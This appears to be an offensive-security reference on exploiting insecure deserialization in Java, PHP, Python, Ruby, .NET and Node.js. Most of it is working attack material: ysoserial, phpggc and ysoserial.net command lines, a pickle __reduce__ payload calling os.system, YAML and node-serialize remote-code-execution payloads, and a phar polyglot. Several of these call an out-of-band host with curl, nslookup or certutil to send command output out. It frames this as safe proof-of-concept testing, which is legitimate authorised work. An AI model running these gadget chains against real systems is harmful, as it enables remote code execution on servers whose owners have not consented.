# Insecure Deserialization — Deep Reference

> A user-controlled serialized object is fed to a deserializer that reconstructs live objects, triggering
> "magic" lifecycle methods (`readObject`, `__wakeup`/`__destruct`, `__reduce__`, `init_with`) and a
> **gadget chain** already present on the classpath → arbitrary code execution. Covers Java, PHP, Python,
> Ruby, .NET, and YAML.

---

## FINGERPRINT BY MAGIC BYTES / MARKERS

```
Java (ObjectInputStream)   AC ED 00 05  (raw)   →  rO0AB...  (Base64)   →  H4sI... if also gzipped
.NET BinaryFormatter       00 01 00 00 00 FF FF FF FF  →  AAEAAAD/////  (Base64)
.NET Json.NET              JSON containing  "$type": "System...., mscorlib"
.NET LosFormatter/VIEWSTATE __VIEWSTATE= ... (Base64, often /wEP...)
PHP serialize()            O:8:"ClassName":N:{...}   |  a:2:{...}  |  s:5:"...";
Python pickle              \x80\x04  (proto4) / \x80\x02 (proto2)  →  gASV / gAJ...  (Base64)
Ruby Marshal               \x04\x08  (raw)   →  BAh...  (Base64)
YAML (PyYAML/Psych)        !!python/object  |  !!ruby/object  |  !!ruby/hash
Node                       node-serialize: {"rce":"_$$ND_FUNC$$_function(){...}()"}
```

**Where to find blobs**: session/`remember_me` cookies, `__VIEWSTATE`, hidden form fields, JWT-adjacent
tokens, cache keys, message-queue payloads, API bodies, file uploads (`.ser`, saved "state"), webhook data.

**Reachability test (do this FIRST, before any RCE chain)**:
- Java: send a **URLDNS** payload (no gadget needed, works on stock JRE) — a DNS hit proves the blob is
  deserialized: `java -jar ysoserial.jar URLDNS 'http://CB.oast.fun/' | base64 -w0`.
- PHP/Python/Ruby/.NET: flip one byte / change class name → a deserialize warning or `InvalidClass`/
  `unserialize()` notice proves it's being parsed = green light.

---

## JAVA

```bash
# 1. Identify usable gadget by what's on the classpath (libs leaked in errors/JARs/headers):
#    CommonsCollections1-7, CommonsBeanutils1, Spring1/2, Groovy1, Hibernate1, JRMPClient, ROME, Clojure...
# 2. Confirm reachability (no RCE):
java -jar ysoserial.jar URLDNS 'http://CB.oast.fun/probe' | base64 -w0
# 3. RCE chain — SAFE read-only command via OOB:
java -jar ysoserial.jar CommonsCollections6 'curl http://CB.oast.fun/`id`' | base64 -w0
java -jar ysoserial.jar Spring1 'nslookup `hostname`.CB.oast.fun' | base64 -w0
# 4. Place result in the cookie/param (Base64) or raw bytes in the body; resend.
```
**Spring/Java endpoints worth probing**: `/jolokia`, `/actuator/env`, `/actuator/jolokia`,
`InvokerTransformer`-style RMI/JMX, `T3` (WebLogic), `JMXInvokerServlet` (JBoss). WebLogic T3/IIOP and
JBoss `JMXInvoker` are classic pre-auth deser RCE.

---

## PHP — OBJECT INJECTION

Trigger: `unserialize($_COOKIE/$_GET/$_POST)`, or `phar://` wrappers reaching a file op (`file_exists`,
`fopen`, `getimagesize`) on attacker-controlled path → metadata deserialization.

```php
// White-box: look for unserialize() on user input, and "magic" methods in loadable classes:
__wakeup() __destruct() __toString() __call() __get()   // these run during/after unserialize
```
```bash
# phpggc auto-builds POP chains for common frameworks (Laravel, Symfony, Monolog, WordPress, Magento...):
phpggc -l                                         # list gadget chains present
phpggc Monolog/RCE1 system 'curl http://CB.oast.fun/`id`'
phpggc Laravel/RCE9 system 'nslookup `hostname`.CB.oast.fun'
# phar polyglot (when only a file op touches your path, not unserialize directly):
phpggc -p phar -o evil.phar Monolog/RCE1 system 'id'   # then access via phar:///path/evil.phar
```
Hand-rolled object-injection skeleton (when no framework gadget exists, find a class with a useful
`__destruct`/`__wakeup`): `O:8:"ClassName":1:{s:3:"cmd";s:2:"id";}`.

> **Real callout — Pornhub $20k**: `phpobject in cookie` → remote shell. A serialized PHP object in a
> **cookie** is the textbook door. Always tamper the session cookie and watch for `unserialize()` warnings.

---

## PYTHON — PICKLE / PyYAML

```python
# pickle: __reduce__ returns (callable, args) executed on load. SAFE OOB form:
import pickle, os, base64
class P:
    def __reduce__(self):
        return (os.system, ("nslookup `whoami`.CB.oast.fun",))
print(base64.b64encode(pickle.dumps(P())).decode())
# Where pickle is reached: caches, sessions (Flask if pickle-based), celery, joblib, ML model files (.pkl).
```
```yaml
# PyYAML yaml.load() WITHOUT SafeLoader (the classic):
!!python/object/apply:os.system ["curl http://CB.oast.fun/`id`"]
!!python/object/apply:subprocess.check_output [["id"]]
# yaml.load(data) and yaml.unsafe_load() are vulnerable; yaml.safe_load() is not.
```

---

## RUBY — MARSHAL / YAML / ERB

```ruby
# Marshal.load on user data → universal deser RCE via known gadget (depends on gems loaded).
# YAML (Psych) — Rails < safe versions, or Psych.load on user input:
--- !ruby/object:Gem::Requirement
requirements:
  - !ruby/object:Gem::Package::TarReader ...   # known Universal RCE gadget chain
# ERB injection (template-adjacent): `<%= system('id') %>` — see ssti.md.
```

---

## .NET

```bash
# ysoserial.net — pick formatter to match what the app uses:
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "nslookup %COMPUTERNAME%.CB.oast.fun"
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "certutil -urlcache -f http://CB.oast.fun/ x"
ysoserial.exe -g WindowsIdentity -f Json.Net -c "..."
# ViewState (when __VIEWSTATE not MAC-protected, or key leaked from web.config/Machine key):
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd" --generator=... --validationkey=... 
```
**Json.NET tell**: `TypeNameHandling` set to `Auto`/`All`/`Objects` + attacker controls `$type` =
arbitrary type instantiation → gadget. Probe with `{"$type":"System.Windows.Data.ObjectDataProvider, ...`.

---

## NODE.JS

```javascript
// node-serialize unserialize() executes IIFE in function payloads:
{"rce":"_$$ND_FUNC$$_function (){require('child_process').exec('nslookup `hostname`.CB.oast.fun')}()"}
// Also: funcster, serialize-to-js, cryo — any lib that revives functions from strings.
```

---

## FALSE-POSITIVE GUARD

| Observation | Check |
|-------------|-------|
| Deserialize stack trace | Proves *parsing happens*, not gadget execution. Build URLDNS / real chain. |
| `InvalidClassException` | Class/serialVersionUID mismatch — blob IS deserialized; pick a classpath gadget. |
| No callback from RCE chain | Wrong gadget (classpath mismatch). Iterate gadget family; confirm reachability w/ URLDNS first. |
| Callback from URLDNS only | Reachability proven; RCE needs a present gadget — note as deserialization-of-untrusted-data lead. |

---

## REAL-REPORT CALLOUTS

- **Pornhub $20k** — `phpobject in cookie` → remote shell/command execution. Cookie-borne PHP object
  injection.
- **shopify-scripts $18k** — Struct type-confusion RCE: exotic deserialization/type confusion inside a
  sandboxed scripting runtime. Sandboxed VMs that revive structured data are deser-adjacent gold.

---

## SAFE-PoC CHECKLIST

```
[ ] Reachability proven first (URLDNS / byte-flip warning) before firing an RCE chain
[ ] RCE chain runs only read-only command exfiltrated over OOB (id / hostname)
[ ] Unique CB subdomain per blob/parameter
[ ] No destructive gadget actions; demonstrate capability and stop
[ ] Captured Collaborator log + the deserialize evidence for the report
```
